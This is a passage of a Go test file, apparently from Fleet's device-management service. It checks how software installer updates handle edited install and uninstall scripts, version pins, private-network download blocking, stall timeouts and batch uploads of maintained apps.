		ds.ValidateReferencedCustomHostVitalsFunc = func(context.Context, []string) error { return nil }
		ds.SoftwareTitleByIDFunc = func(context.Context, uint, *uint, fleet.TeamFilter) (*fleet.SoftwareTitle, error) {
			return &fleet.SoftwareTitle{ID: titleID, Name: "App", SoftwareInstallersCount: 1}, nil
		}
		ds.GetMaintainedAppByIDFunc = func(context.Context, uint, *uint) (*fleet.MaintainedApp, error) {
			return &fleet.MaintainedApp{ID: fmaID, Name: "App", Slug: "app/darwin", Platform: "darwin"}, nil
		}
		ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(context.Context, *uint, uint, bool) (*fleet.SoftwareInstaller, error) {
			return installer, nil
		}
		ds.GetSoftwareInstallerMetadataByTeamTitleAndInstallerIDFunc = func(context.Context, *uint, uint, uint, bool) (*fleet.SoftwareInstaller, error) {
			return installer, nil
		}
		ds.GetPatchPolicyFunc = func(context.Context, *uint, uint) (*fleet.PatchPolicyData, error) {
			return nil, &notFoundError{}
		}
		ds.GetPinnedVersionFunc = func(context.Context, *uint, uint) (*string, error) {
			if pinnedVersion == "" {
				return nil, sql.ErrNoRows
			}
			return &pinnedVersion, nil
		}
		// cache the manifest version next to the installer's version, newest first, like the
		// FMA auto-update does
		manifestInstallerID := installerID + 1
		ds.GetFleetMaintainedVersionsByTitleIDFunc = func(context.Context, *uint, uint) ([]fleet.FleetMaintainedVersion, error) {
			return []fleet.FleetMaintainedVersion{
				{ID: manifestInstallerID, Version: manifestVersion},
				{ID: installerID, Version: "1.0"},
			}, nil
		}
		// switch the active installer to a copy of the installer on the manifest version, the FMA
		// auto-update copies the edited flags and scripts across
		ds.SetFleetMaintainedAppActiveInstallerFunc = func(ctx context.Context, payload *fleet.UpdateSoftwareInstallerPayload, activeInstallerID uint) error {
			manifestVersionInstaller := *installer
			manifestVersionInstaller.InstallerID = activeInstallerID
			manifestVersionInstaller.Version = manifestVersion
			installer = &manifestVersionInstaller
			return nil
		}
		ds.ProcessInstallerUpdateSideEffectsFunc = func(context.Context, uint, bool, bool) error { return nil }
		ds.GetSummaryHostSoftwareInstallsFunc = func(context.Context, uint) (*fleet.SoftwareInstallerStatusSummary, error) {
			return nil, nil
		}
		baseSvc.NewActivityFunc = func(context.Context, *fleet.User, fleet.ActivityDetails) error { return nil }

		// copy the payload, the service changes the installer ID on it after the save when it
		// updates the installer to the manifest version
		var saved *fleet.UpdateSoftwareInstallerPayload
		ds.SaveInstallerUpdatesFunc = func(ctx context.Context, payload *fleet.UpdateSoftwareInstallerPayload) error {
			savedPayload := *payload
			saved = &savedPayload
			return nil
		}

		ctx := authz_ctx.NewContext(t.Context(), &authz_ctx.AuthorizationContext{})
		ctx = viewer.NewContext(ctx, viewer.Viewer{User: &fleet.User{ID: 1, GlobalRole: new(fleet.RoleAdmin)}})

		return svc, ctx, func() *fleet.UpdateSoftwareInstallerPayload { return saved }
	}

	update := func(t *testing.T, svc *Service, ctx context.Context, payload *fleet.UpdateSoftwareInstallerPayload) {
		t.Helper()
		teamID := uint(0)
		payload.TitleID = titleID
		payload.TeamID = &teamID
		_, err := svc.UpdateSoftwareInstaller(ctx, payload)
		require.NoError(t, err)
	}

	t.Run("editing the install script marks only the install script", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, false, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript: new("#!/bin/sh\necho custom\n"),
		})

		require.NotNil(t, saved())
		require.True(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("editing the uninstall script marks only the uninstall script", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, false, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			UninstallScript: new("#!/bin/sh\necho custom uninstall\n"),
		})

		require.NotNil(t, saved())
		require.False(t, saved().InstallScriptEdited)
		require.True(t, saved().UninstallScriptEdited)
	})

	t.Run("resubmitting the stored script is not an edit", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, false, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript:   new(storedInstall),
			PreInstallQuery: new("SELECT 1"),
		})

		require.NotNil(t, saved())
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("an existing edit survives an update that leaves the scripts alone", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			PreInstallQuery: new("SELECT 1"),
		})

		require.NotNil(t, saved())
		require.True(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing an edited install script returns it to Fleet management", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestInstall, *saved().InstallScript)
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing an edited install script works without a package default", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "1.0", "", "dmg")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestInstall, *saved().InstallScript)
		require.False(t, saved().InstallScriptEdited)
	})

	t.Run("clearing an edited uninstall script returns it to Fleet management", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, true, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			UninstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestUninstall, *saved().UninstallScript)
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing an edited uninstall script works without a package default", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, true, "1.0", "", "dmg")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			UninstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestUninstall, *saved().UninstallScript)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing an edited uninstall script leaves an edited install script marked", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, true, "1.0", "")

		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			UninstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.True(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing an unedited install script on a pkg installer", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, false, "1.0", "")

		// send an empty install script, the manifest script should replace the stored one
		// instead of the generic pkg script, and the edited flag should be left unset
		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestInstall, *saved().InstallScript)
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing both unedited scripts on a dmg installer", func(t *testing.T) {
		svc, ctx, saved := setup(t, false, false, "1.0", "", "dmg")

		// send both scripts empty, the update should succeed with the manifest scripts
		update(t, svc, ctx, &fleet.UpdateSoftwareInstallerPayload{
			InstallScript:   new(""),
			UninstallScript: new(""),
		})

		require.NotNil(t, saved())
		require.Equal(t, manifestInstall, *saved().InstallScript)
		require.Equal(t, manifestUninstall, *saved().UninstallScript)
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
	})

	t.Run("clearing both edited scripts on an installer older than the manifest version", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, true, "2.0", "")
		teamID := uint(0)

		// send both scripts empty, the installer on the manifest version should be saved with the
		// manifest scripts and returned, and the old installer should not be saved
		got, err := svc.UpdateSoftwareInstaller(ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:         titleID,
			TeamID:          &teamID,
			InstallScript:   new(""),
			UninstallScript: new(""),
		})
		require.NoError(t, err)

		require.NotNil(t, saved())
		require.Equal(t, installerID+1, saved().InstallerID)
		require.Equal(t, manifestInstall, *saved().InstallScript)
		require.Equal(t, manifestUninstall, *saved().UninstallScript)
		require.False(t, saved().InstallScriptEdited)
		require.False(t, saved().UninstallScriptEdited)
		require.Equal(t, installerID+1, got.InstallerID)
		require.Equal(t, "2.0", got.Version)
	})

	t.Run("clearing an edited install script on an installer older than a manifest version that isn't downloaded", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "2.0", "")
		teamID := uint(0)
		svc.ds.(*mock.Store).GetFleetMaintainedVersionsByTitleIDFunc = func(context.Context, *uint, uint) ([]fleet.FleetMaintainedVersion, error) {
			return []fleet.FleetMaintainedVersion{{ID: installerID, Version: "1.0"}}, nil
		}

		// send an empty install script with only the old version cached, the update should fail
		// without saving
		_, err := svc.UpdateSoftwareInstaller(ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &teamID,
			InstallScript: new(""),
		})

		require.ErrorContains(t, err, "Default scripts are only available for version 2.0, and this software is on version 1.0")
		require.Nil(t, saved())
	})

	t.Run("clearing an edited install script while changing the pinned version", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "2.0", "1.0")
		teamID := uint(0)

		// send an empty install script and Latest as the version, the update should be rejected
		// for changing the version with other fields
		_, err := svc.UpdateSoftwareInstaller(ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &teamID,
			InstallScript: new(""),
			PinnedVersion: new(""),
		})

		require.ErrorContains(t, err, `"version" can't be changed at the same time as other fields`)
		require.Nil(t, saved())
	})

	t.Run("clearing an edited install script on an installer pinned to an older major version", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "2.0", "^1")
		teamID := uint(0)

		// send an empty install script, the caret pin should keep the installer on its major version
		// and the update should be rejected without saving
		_, err := svc.UpdateSoftwareInstaller(ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &teamID,
			InstallScript: new(""),
		})

		require.ErrorContains(t, err, "Default scripts are only available for version 2.0, and this software is on version 1.0")
		require.Nil(t, saved())
	})

	t.Run("clearing an edited install script on an installer pinned to an older version", func(t *testing.T) {
		svc, ctx, saved := setup(t, true, false, "2.0", "1.0")
		teamID := uint(0)

		// send an empty install script, the pin should keep the installer on its version and the
		// update should be rejected without saving
		_, err := svc.UpdateSoftwareInstaller(ctx, &fleet.UpdateSoftwareInstallerPayload{
			TitleID:       titleID,
			TeamID:        &teamID,
			InstallScript: new(""),
		})

		require.ErrorContains(t, err, "Default scripts are only available for version 2.0, and this software is on version 1.0")
		require.Nil(t, saved())
	})
}

// Not parallel: the blocking mode is process-global, so this must not overlap
// with other outbound requests in the package.
func TestDownloadInstallerURLBlocksPrivateNetworks(t *testing.T) {
	var hits atomic.Int64
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		hits.Add(1)
		_, _ = io.WriteString(w, "#!/bin/sh\ninternal\n")
	}))
	t.Cleanup(srv.Close)

	const maxSize = 512 * 1024 * 1024 // 512 MiB, generous for test payloads

	tests := []struct {
		name      string
		mode      fleethttp.NetworkBlockingMode
		wantReach bool
	}{
		{"disabled", fleethttp.BlockingDisabled, true},
		{"bypass all", fleethttp.BlockingBypassAll, true},
		{"full", fleethttp.BlockingFull, false},
		{"private allowed", fleethttp.BlockingPrivateAllowed, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			fleethttp.SetNetworkBlockingMode(tt.mode)
			t.Cleanup(func() { fleethttp.SetNetworkBlockingMode(fleethttp.BlockingDisabled) })

			before := hits.Load()
			resp, tfr, err := downloadInstallerURL(t.Context(), srv.URL+"/installer.sh", "", maxSize)
			if tfr != nil {
				t.Cleanup(func() { tfr.Close() })
			}
			if tt.wantReach {
				require.NoError(t, err)
				require.Equal(t, http.StatusOK, resp.StatusCode)
			} else {
				require.ErrorIs(t, err, fleethttp.ErrPrivateNetworkBlocked)
			}
			// Assert on the connection, not just the error: the reachable rows
			// prove the listener is up.
			require.Equal(t, tt.wantReach, hits.Load() > before)
		})
	}
}

// Not parallel: it shortens the package-level stall timeout.
func TestDownloadInstallerURLStall(t *testing.T) {
	orig := installerDownloadStallTimeout
	installerDownloadStallTimeout = 500 * time.Millisecond
	t.Cleanup(func() { installerDownloadStallTimeout = orig })

	const maxSize = 512 * 1024 * 1024 // 512 MiB, generous for test payloads

	// Stalled handlers return once the download gives up, which closes the connection and cancels r.Context().
	newServer := func(t *testing.T, handler http.HandlerFunc) *httptest.Server {
		srv := httptest.NewServer(handler)
		t.Cleanup(srv.Close)
		return srv
	}

	t.Run("stall after headers", func(t *testing.T) {
		srv := newServer(t, func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Length", "1024")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("partial"))
			w.(http.Flusher).Flush()
			<-r.Context().Done()
		})

		start := time.Now()
		_, tfr, err := downloadInstallerURL(t.Context(), srv.URL+"/installer.pkg", "", maxSize)
		require.Nil(t, tfr)
		require.ErrorIs(t, err, errInstallerDownloadStalled)
		require.ErrorContains(t, err, "no data received")
		require.Less(t, time.Since(start), 5*time.Second)
	})

	t.Run("stall before headers", func(t *testing.T) {
		srv := newServer(t, func(_ http.ResponseWriter, r *http.Request) {
			<-r.Context().Done()
		})

		start := time.Now()
		_, tfr, err := downloadInstallerURL(t.Context(), srv.URL+"/installer.pkg", "", maxSize)
		require.Nil(t, tfr)
		require.ErrorIs(t, err, errInstallerDownloadStalled)
		require.ErrorContains(t, err, "no data received")
		require.Less(t, time.Since(start), 5*time.Second)
	})

	t.Run("slow but progressing", func(t *testing.T) {
		// One byte every 50ms for 1s: twice the stall timeout in total, but never 500ms without bytes.
		const size = 20
		srv := newServer(t, func(w http.ResponseWriter, _ *http.Request) {
			w.Header().Set("Content-Length", fmt.Sprint(size))
			w.WriteHeader(http.StatusOK)
			for range size {
				time.Sleep(50 * time.Millisecond)
				_, _ = w.Write([]byte("x"))
				w.(http.Flusher).Flush()
			}
		})

		resp, tfr, err := downloadInstallerURL(t.Context(), srv.URL+"/installer.pkg", "", maxSize)
		require.NoError(t, err)
		t.Cleanup(func() { tfr.Close() })
		require.Equal(t, http.StatusOK, resp.StatusCode)
		body, err := io.ReadAll(tfr)
		require.NoError(t, err)
		require.Len(t, body, size)
	})
}

func TestFillSoftwareInstallerPayloadFromExistingUpgradeCode(t *testing.T) {
	cases := []struct {
		name, code, bundle, source, wantIdentity string
	}{
		{name: "coded msi", code: "code", source: "programs", wantIdentity: "code"},
		{name: "no code", source: "programs", wantIdentity: "title"},
		{name: "bundle wins", code: "code", bundle: "bundle", source: "programs", wantIdentity: "bundle"},
		{name: "code ignored outside programs", code: "code", source: "apps", wantIdentity: "title"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			svc := newTestService(t, new(mock.Store))
			existing := &fleet.ExistingSoftwareInstaller{Title: "title", Source: c.source, UpgradeCode: c.code, PackageIDs: []string{"product"}}
			if c.bundle != "" {
				existing.BundleIdentifier = &c.bundle
			}
			payload := &fleet.UploadSoftwareInstallerPayload{UninstallScript: "custom script"}
			require.NoError(t, svc.fillSoftwareInstallerPayloadFromExisting(t.Context(), payload, existing, "hash"))
			require.Equal(t, c.code, payload.UpgradeCode)
			require.Equal(t, c.wantIdentity, payload.UniqueIdentifier())
			require.Equal(t, "custom script", payload.UninstallScript)
		})
	}
}

func TestSoftwareBatchUploadMSIReuseUninstallScript(t *testing.T) {
	const code = "{B681CB20-107E-428A-9B14-2D3C1AFED244}"
	productDefault := file.GetUninstallScript("msi")
	cases := []struct {
		name, code, script, wantRaw string
	}{
		{name: "omitted with code", code: code, wantRaw: file.UninstallMsiWithUpgradeCodeScript},
		{name: "omitted without code", wantRaw: productDefault},
		{name: "custom script with upgrade code variable", code: code, script: "Write-Output $UPGRADE_CODE", wantRaw: "Write-Output $UPGRADE_CODE"},
		// Fresh parsing normalizes this to the upgrade code script; reuse keeps explicit scripts as written.
		{name: "explicit product code default", code: code, script: productDefault, wantRaw: productDefault},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ds := new(mock.Store)
			ds.TeamLiteFunc = func(ctx context.Context, tmID uint) (*fleet.TeamLite, error) {
				return &fleet.TeamLite{ID: tmID}, nil
			}
			ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
				return map[uint][]*fleet.ExistingSoftwareInstaller{1: {{
					Title: "MSI", Extension: "msi", Filename: "test.msi", Platform: "windows", Source: "programs",
					UpgradeCode: c.code, PackageIDs: []string{"product-id"},
				}}}, nil
			}
			ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
				return nil, nil
			}
			var applied []*fleet.UploadSoftwareInstallerPayload
			ds.BatchSetSoftwareInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) {
				applied = installers
				return nil, nil
			}
			ds.BatchSetInHouseAppsInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) error {
				return nil
			}
			ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(ctx context.Context) error { return nil }

			svc := newTestService(t, ds)
			svc.keyValueStore, _ = inMemoryKeyValueStore()
			svc.softwareInstallStore = &mocksoftware.SoftwareInstallerStore{
				ExistsFunc: func(ctx context.Context, id string) (bool, error) { return true, nil },
			}

			svc.softwareBatchUpload("req-uuid", new(uint(1)), 1, []*fleet.SoftwareInstallerPayload{{SHA256: "hash", UninstallScript: c.script}}, false)

			status, err := svc.keyValueStore.Get(t.Context(), batchSoftwarePrefix+"req-uuid")
			require.NoError(t, err)
			require.NotNil(t, status)
			require.Equal(t, batchSetCompleted, *status)
			require.Len(t, applied, 1)
			require.Equal(t, c.code, applied[0].UpgradeCode)
			want := &fleet.UploadSoftwareInstallerPayload{Extension: "msi", UpgradeCode: c.code, PackageIDs: []string{"product-id"}, UninstallScript: c.wantRaw}
			require.NoError(t, preProcessUninstallScript(want))
			require.Equal(t, want.UninstallScript, applied[0].UninstallScript)
		})
	}
}

func TestSoftwareBatchUploadKeepsTitleAttachedByName(t *testing.T) {
	run := func(t *testing.T, dryRun bool, resolveErr error) (status string, deleted *string) {
		ds := new(mock.Store)
		ds.TeamLiteFunc = func(ctx context.Context, tmID uint) (*fleet.TeamLite, error) {
			return &fleet.TeamLite{ID: tmID}, nil
		}
		ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
			title, bundle := "ForkLift", "com.example.forklift"
			if sha256 == "new-hash" {
				title, bundle = "New App", "com.example.new"
			}
			return map[uint][]*fleet.ExistingSoftwareInstaller{1: {{
				Title: title, Extension: "pkg", Filename: title + ".pkg", Platform: "darwin", Source: "apps",
				BundleIdentifier: &bundle, PackageIDs: []string{bundle},
			}}}, nil
		}
		ds.GetExistingSoftwareInstallerTitleIDFunc = func(ctx context.Context, payload *fleet.UploadSoftwareInstallerPayload) (uint, error) {
			require.True(t, ctxdb.IsPrimaryRequired(ctx))
			switch {
			case payload.Title == "New App":
				return 0, &notFoundError{}
			case resolveErr != nil:
				return 0, resolveErr
			case payload.Title == "ForkLift" && payload.BundleIdentifier == "com.example.forklift":
				return 20, nil
			}
			return 99, nil
		}
		// Title 20 came from inventory (lowercase name); title 5 is another title displayed as "ForkLift".
		ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
			return []fleet.DeletedSoftwarePackage{{TitleID: 20, DisplayName: "forklift"}, {TitleID: 5, DisplayName: "ForkLift"}}, nil
		}
		ds.BatchSetSoftwareInstallersFunc = func(context.Context, *uint, []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) { return nil, nil }
		ds.BatchSetInHouseAppsInstallersFunc = func(context.Context, *uint, []*fleet.UploadSoftwareInstallerPayload) error { return nil }
		ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(context.Context) error { return nil }

		svc := newTestService(t, ds)
		svc.keyValueStore, _ = inMemoryKeyValueStore()
		svc.softwareInstallStore = &mocksoftware.SoftwareInstallerStore{
			ExistsFunc: func(ctx context.Context, id string) (bool, error) { return true, nil },
		}
		svc.softwareBatchUpload("req-uuid", new(uint(1)), 1, []*fleet.SoftwareInstallerPayload{{SHA256: "new-hash"}, {SHA256: "forklift-hash"}}, dryRun)

		got, err := svc.keyValueStore.Get(t.Context(), batchSoftwarePrefix+"req-uuid")
		require.NoError(t, err)
		require.NotNil(t, got)
		deleted, err = svc.keyValueStore.Get(t.Context(), batchSoftwarePrefix+"req-uuid"+batchSoftwareDeletedSuffix)
		require.NoError(t, err)
		return *got, deleted
	}

	for _, dryRun := range []bool{true, false} {
		t.Run(fmt.Sprintf("dry run %t reports only the title no payload resolves to", dryRun), func(t *testing.T) {
			status, deleted := run(t, dryRun, nil)
			require.Equal(t, batchSetCompleted, status)
			require.NotNil(t, deleted)
			var got []fleet.DeletedSoftwarePackage
			require.NoError(t, json.Unmarshal([]byte(*deleted), &got))
			require.Equal(t, []fleet.DeletedSoftwarePackage{{TitleID: 5, DisplayName: "ForkLift"}}, got)
		})
	}

	t.Run("a resolver error fails the batch", func(t *testing.T) {
		status, deleted := run(t, true, errors.New("boom"))
		require.Contains(t, status, batchSetFailedPrefix)
		require.Contains(t, status, "boom")
		require.Nil(t, deleted)
	})
}

func TestSoftwareBatchUploadWindowsFMAKeepsManifestUninstallScript(t *testing.T) {
	const (
		code       = "{B681CB20-107E-428A-9B14-2D3C1AFED244}"
		cachedHash = "1111111111111111111111111111111111111111111111111111111111111111"
		uninstall  = "msiexec /x '{B681CB20-107E-428A-9B14-2D3C1AFED244}' /qn"
	)
	manifestServer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		assert.NoError(t, json.NewEncoder(w).Encode(ma.FMAManifestFile{
			Versions: []*ma.FMAManifestApp{{
				Version:            "1.0",
				InstallerURL:       "https://example.com/app.msi",
				SHA256:             cachedHash,
				UpgradeCode:        code,
				InstallScriptRef:   "install",
				UninstallScriptRef: "uninstall",
			}},
			Refs: map[string]string{"install": "msiexec /i app.msi", "uninstall": uninstall},
		}))
	}))
	t.Cleanup(manifestServer.Close)
	dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifestServer.URL, t)

	ds := new(mock.Store)
	ds.GetMaintainedAppBySlugFunc = func(ctx context.Context, slug string, teamID *uint) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{ID: 1, Name: "App", Platform: "windows", Slug: slug}, nil
	}
	ds.TeamLiteFunc = func(ctx context.Context, tmID uint) (*fleet.TeamLite, error) {
		return &fleet.TeamLite{ID: tmID}, nil
	}
	ds.GetTeamsWithInstallerByHashFunc = func(ctx context.Context, sha256, url string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
		return nil, nil
	}
	ds.HasFMAInstallerVersionFunc = func(ctx context.Context, tmID *uint, fmaID uint, version string) (bool, string, error) {
		return true, cachedHash, nil
	}
	ds.GetSoftwareInstallersPendingDeletionFunc = func(ctx context.Context, tmID *uint, incoming []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		return nil, nil
	}
	var applied []*fleet.UploadSoftwareInstallerPayload
	ds.BatchSetSoftwareInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) {
		applied = installers
		return nil, nil
	}
	ds.BatchSetInHouseAppsInstallersFunc = func(ctx context.Context, tmID *uint, installers []*fleet.UploadSoftwareInstallerPayload) error {
		return nil
	}
	ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(ctx context.Context) error { return nil }

	svc := newTestService(t, ds)
	svc.keyValueStore, _ = inMemoryKeyValueStore()
	svc.softwareInstallStore = &mocksoftware.SoftwareInstallerStore{
		ExistsFunc: func(ctx context.Context, id string) (bool, error) { return id == cachedHash, nil },
	}

	payload := &fleet.SoftwareInstallerPayload{Slug: new("app/windows")}
	require.NoError(t, svc.maintainedAppFromSlug(t.Context(), payload))
	svc.softwareBatchUpload("req-uuid", new(uint(1)), 1, []*fleet.SoftwareInstallerPayload{payload}, false)

	status, err := svc.keyValueStore.Get(t.Context(), batchSoftwarePrefix+"req-uuid")
	require.NoError(t, err)
	require.NotNil(t, status)
	require.Equal(t, batchSetCompleted, *status)
	require.Len(t, applied, 1)
	require.Empty(t, applied[0].PackageIDs)
	require.Equal(t, code, applied[0].UpgradeCode)
	require.Equal(t, uninstall, applied[0].UninstallScript)
}

type fmaRecoveryBatchOptions struct {
	pin, hash, version, platform string
	body                         []byte
	dryRun, present, cached      bool
	existsErr                    error
}

type fmaRecoveryBatchResult struct {
	status    string
	downloads int32
	stored    []byte
	applied   []*fleet.UploadSoftwareInstallerPayload
	ds        *mock.Store
	store     *mocksoftware.SoftwareInstallerStore
}

func runFMARecoveryBatch(t *testing.T, opts fmaRecoveryBatchOptions) *fmaRecoveryBatchResult {
	t.Helper()
	if opts.body == nil {
		opts.body = []byte("installer bytes")
	}
	if opts.hash == "" {
		opts.hash = fmt.Sprintf("%x", sha256.Sum256(opts.body))
	}
	if opts.version == "" {
		opts.version = "1.0"
	}
	if opts.platform == "" {
		opts.platform = "windows"
	}
	r := &fmaRecoveryBatchResult{ds: new(mock.Store)}
	var downloads atomic.Int32
	installer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		downloads.Add(1)
		_, _ = w.Write(opts.body)
	}))
	t.Cleanup(installer.Close)
	filename := "app.exe"
	if opts.platform == "darwin" {
		filename = "app.pkg"
	}
	url := installer.URL + "/" + filename
	manifest := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		_ = json.NewEncoder(w).Encode(ma.FMAManifestFile{
			Versions: []*ma.FMAManifestApp{{Version: opts.version, SHA256: opts.hash,
				InstallerURL: url, InstallScriptRef: "i", UninstallScriptRef: "u",
				Queries: ma.FMAQueries{Exists: "SELECT 1"}}},
			Refs: map[string]string{"i": "echo install", "u": "echo uninstall"},
		})
	}))
	t.Cleanup(manifest.Close)
	dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_BASE_URL", manifest.URL, t)
	dev_mode.SetOverride("FLEET_DEV_MAINTAINED_APPS_FALLBACK_BASE_URL", manifest.URL, t)
	ds := r.ds
	ds.TeamLiteFunc = func(ctx context.Context, id uint) (*fleet.TeamLite, error) { return &fleet.TeamLite{ID: id}, nil }
	ds.GetTeamsWithInstallerByHashFunc = func(context.Context, string, string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
		return nil, nil
	}
	ds.GetInstallerByTeamAndURLFunc = func(context.Context, *uint, string) (*fleet.ExistingSoftwareInstaller, error) { return nil, nil }
	ds.HasFMAInstallerVersionFunc = func(context.Context, *uint, uint, string) (bool, string, error) { return opts.cached, opts.hash, nil }
	ds.GetCachedFMAInstallerMetadataFunc = func(context.Context, *uint, uint, string) (*fleet.MaintainedApp, error) {
		return &fleet.MaintainedApp{Version: "1.0", SHA256: opts.hash, InstallerURL: url,
			Platform: opts.platform, InstallScript: "echo install", UninstallScript: "echo uninstall"}, nil
	}
	ds.GetFleetMaintainedVersionsByTitleIDFunc = func(context.Context, *uint, uint) ([]fleet.FleetMaintainedVersion, error) {
		return []fleet.FleetMaintainedVersion{{ID: 9, Version: "1.0"}}, nil
	}
	ds.GetSoftwareInstallersPendingDeletionFunc = func(context.Context, *uint, []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		return nil, nil
	}
	ds.BatchSetSoftwareInstallersFunc = func(_ context.Context, _ *uint, p []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) {
		r.applied = p
		return nil, nil
	}
	ds.BatchSetInHouseAppsInstallersFunc = func(context.Context, *uint, []*fleet.UploadSoftwareInstallerPayload) error { return nil }
	ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(context.Context) error { return nil }
	r.store = &mocksoftware.SoftwareInstallerStore{
		ExistsFunc: func(context.Context, string) (bool, error) { return opts.present, opts.existsErr },
		PutFunc: func(_ context.Context, id string, content io.ReadSeeker) error {
			var err error
			r.stored, err = io.ReadAll(content)
			return err
		},
	}
	svc := newTestService(t, ds)
	svc.softwareInstallStore = r.store
	kvs, _ := inMemoryKeyValueStore()
	svc.keyValueStore = kvs
	p := &fleet.SoftwareInstallerPayload{Slug: new("example/" + opts.platform), RollbackVersion: opts.pin,
		MaintainedApp: &fleet.MaintainedApp{ID: 7, Name: "Example", Slug: "example/" + opts.platform,
			Platform: opts.platform, UniqueIdentifier: "example", TitleID: new(uint(1))}}
	svc.softwareBatchUpload("fma-recovery", new(uint(1)), 1, []*fleet.SoftwareInstallerPayload{p}, opts.dryRun)
	status, err := kvs.Get(t.Context(), batchSoftwarePrefix+"fma-recovery")
	require.NoError(t, err)
	require.NotNil(t, status)
	r.status, r.downloads = *status, downloads.Load()
	return r
}

func TestSoftwareBatchUploadFMAMissingBytes(t *testing.T) {
	for _, tc := range []struct{ name, pin, platform, version string }{
		{name: "darwin", platform: "darwin"}, {name: "windows", platform: "windows"},
		{name: "literal pin", pin: "1.0"}, {name: "caret fallback", pin: "^1", version: "2.0"},
	} {
